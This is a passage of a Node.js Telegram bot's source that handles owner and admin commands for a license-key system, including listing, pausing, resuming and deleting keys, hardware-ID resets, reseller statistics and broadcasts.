        bot.sendMessage(chatId, `✅ HWID Reset! ${targetKey} unlocked.`);
    } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
});

bot.onText(/\/mykeys/, async (msg) => {
    const chatId = msg.from.id;
    if (!(await isAdmin(chatId))) return bot.sendMessage(chatId, "❌ Unauthorized!");
    try {
        const keys = await KeyModel.find({ createdBy: chatId }).sort({ expiry: -1 }).limit(25);
        if (keys.length === 0) return bot.sendMessage(chatId, "📂 No keys yet.");
        let m = "📋 YOUR KEYS (Last 25):\n\n";
        keys.forEach((k, i) => {
            const st = buildKeyStatus(k);
            const icon = st.isPaused ? "⏸️" : (st.expired ? "🔴" : "🟢");
            const lock = k.deviceLimit === 'unlimited' ? '♾️' : (k.hwid ? "🔒" : "🔓");
            const dur = k.durationLabel || '?';
            m += `${i + 1}. ${k.key} [${k.panel || 'DEFAULT'}] | ${dur} | ${icon} ${lock}\n`;
        });
        bot.sendMessage(chatId, m);
    } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
});

// ============================================================
// OWNER-ONLY BULK MGMT
// ============================================================
bot.onText(/\/pausekeys/, async (msg) => {
    const chatId = msg.from.id;
    if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
    try {
        const currentTime = serverNow();
        const activeKeys = await KeyModel.find({ isPaused: false, expiry: { $gt: currentTime } });
        let count = 0;
        for (const k of activeKeys) {
            k.pausedRemainingTime = k.expiry - currentTime;
            k.isPaused = true;
            await k.save();
            count++;
        }
        bot.sendMessage(chatId, `⏸️ ${count} keys paused!`);
    } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
});

bot.onText(/\/unpausekeys/, async (msg) => {
    const chatId = msg.from.id;
    if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
    try {
        const pausedKeys = await KeyModel.find({ isPaused: true });
        const currentTime = serverNow();
        let count = 0;
        for (const k of pausedKeys) {
            k.expiry = currentTime + (k.pausedRemainingTime || 0);
            k.isPaused = false;
            k.pausedRemainingTime = 0;
            await k.save();
            count++;
        }
        bot.sendMessage(chatId, `▶️ ${count} keys resumed!`);
    } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
});

bot.onText(/\/resellerstats/, async (msg) => {
    const chatId = msg.from.id;
    if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
    try {
        const stats = await KeyModel.aggregate([
            { $group: { _id: "$createdBy", totalKeys: { $sum: 1 } } },
            { $sort: { totalKeys: -1 } }
        ]);
        let m = "📊 RESELLER STATS:\n\n";
        stats.forEach((st, idx) => {
            const nameLabel = (st._id === MAIN_OWNER_ID) ? "Main Owner" : `Admin ${st._id}`;
            m += `${idx + 1}. ${nameLabel} — ${st.totalKeys} keys\n`;
        });
        bot.sendMessage(chatId, m);
    } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
});

bot.onText(/\/resellerkeys(?: (.+))?/, async (msg, match) => {
    const chatId = msg.from.id;
    if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
    const resellerId = parseInt(match[1]);
    if (!resellerId || isNaN(resellerId)) return bot.sendMessage(chatId, "⚠️ Usage: /resellerkeys 123456789");
    try {
        const keys = await KeyModel.find({ createdBy: resellerId }).sort({ expiry: -1 }).limit(25);
        if (keys.length === 0) return bot.sendMessage(chatId, "📂 No keys.");
        let m = `📋 Keys by ${resellerId}:\n\n`;
        keys.forEach((k, i) => {
            const st = buildKeyStatus(k);
            const s = st.isPaused ? "⏸️" : (st.expired ? "🔴" : "🟢");
            const l = k.deviceLimit === 'unlimited' ? '♾️' : (k.hwid ? "🔒" : "🔓");
            m += `${i + 1}. ${k.key} [${k.panel || 'DEFAULT'}] (${s} ${l})\n`;
        });
        bot.sendMessage(chatId, m);
    } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
});

bot.onText(/\/resellerdelkeys(?: (.+))?/, async (msg, match) => {
    const chatId = msg.from.id;
    if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
    const resellerId = parseInt(match[1]);
    if (!resellerId || isNaN(resellerId)) return bot.sendMessage(chatId, "⚠️ Usage: /resellerdelkeys 123456789");
    try {
        const result = await KeyModel.deleteMany({ createdBy: resellerId });
        bot.sendMessage(chatId, `✅ Deleted ${result.deletedCount} keys of ${resellerId}.`);
    } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
});

bot.onText(/\/delallkeys/, async (msg) => {
    const chatId = msg.from.id;
    if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
    try {
        const result = await KeyModel.deleteMany({});
        bot.sendMessage(chatId, `🗑️ Deleted ${result.deletedCount} keys!`);
    } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
});

bot.onText(/\/deloldkeys/, async (msg) => {
    const chatId = msg.from.id;
    if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
    try {
        const currentTime = serverNow();
        const result = await KeyModel.deleteMany({ $or: [{ expiry: { $lt: currentTime } }, { hwid: null }] });
        bot.sendMessage(chatId, `🧹 Removed ${result.deletedCount} old keys!`);
    } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
});

bot.onText(/\/allkeys/, async (msg) => {
    const chatId = msg.from.id;
    if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
    try {
        const keys = await KeyModel.find({}).sort({ expiry: -1 }).limit(25);
        if (keys.length === 0) return bot.sendMessage(chatId, "📂 No keys.");
        let m = "📋 ALL RECENT KEYS (Max 25):\n\n";
        keys.forEach((k, i) => {
            const st = buildKeyStatus(k);
            const s = st.isPaused ? "⏸️" : (st.expired ? "🔴" : "🟢");
            const l = k.deviceLimit === 'unlimited' ? '♾️' : (k.hwid ? "🔒" : "🔓");
            m += `${i + 1}. ${k.key} [${k.panel || 'DEFAULT'}] (${s} ${l}) [${k.createdBy}]\n`;
        });
        bot.sendMessage(chatId, m);
    } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
});

bot.onText(/\/systemstats/, async (msg) => {
    const chatId = msg.from.id;
    if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
    try {
        const totalKeys = await KeyModel.countDocuments();
        const pausedKeysCount = await KeyModel.countDocuments({ isPaused: true });
        const expiredKeys = await KeyModel.countDocuments({ expiry: { $lt: serverNow() }, isPaused: false });
        const activeKeys = totalKeys - expiredKeys - pausedKeysCount;
        const lockedKeys = await KeyModel.countDocuments({ hwid: { $ne: null } });
        const unlimitedKeys = await KeyModel.countDocuments({ deviceLimit: 'unlimited' });
        const totalAdmins = await AdminModel.countDocuments();
        const maintenanceStatus = await isMaintenanceMode();
        let statsMsg = "📊 SYSTEM STATS 📊\n\n";
        statsMsg += `🔧 Maintenance: ${maintenanceStatus ? '🔒 ON' : '🔓 OFF'}\n`;
        statsMsg += `📦 Total Keys: ${totalKeys}\n`;
        statsMsg += `🟢 Active: ${activeKeys}\n`;
        statsMsg += `⏸️ Paused: ${pausedKeysCount}\n`;
        statsMsg += `🔴 Expired: ${expiredKeys}\n`;
        statsMsg += `🔒 Locked (Single): ${lockedKeys}\n`;
        statsMsg += `♾️ Unlimited: ${unlimitedKeys}\n`;
        statsMsg += `👥 Admins: ${totalAdmins}\n`;
        statsMsg += `📱 Online devices: ${[...activeDevices.values()].filter(d => Date.now() - d.lastSeen < DEVICE_TIMEOUT_MS).length}\n`;
        bot.sendMessage(chatId, statsMsg);
    } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
});

bot.onText(/\/broadcast(?: (.+))?/, async (msg, match) => {
    const chatId = msg.from.id;
    if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
    const broadcastMsg = match[1] ? match[1].trim() : "";
    if (!broadcastMsg) return bot.sendMessage(chatId, "⚠️ Usage: /broadcast Your message");
    try {
        const admins = await AdminModel.find({});
        let count = 0;
        for (const admin of admins) {
            try {
                await bot.sendMessage(admin.userId, `📢 ANNOUNCEMENT:\n\n${broadcastMsg}`);
                count++;
            } catch (err) {}
        }
        bot.sendMessage(chatId, `✅ Sent to ${count} admins!`);
    } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
});

// --- SAFETY ---
process.on('uncaughtException', (err) => console.error('Uncaught Exception:', err));
process.on('unhandledRejection', (reason) => console.error('Unhandled Rejection:', reason));

app.listen(PORT, () => {
    console.log(`Server running on port ${PORT}`);
});
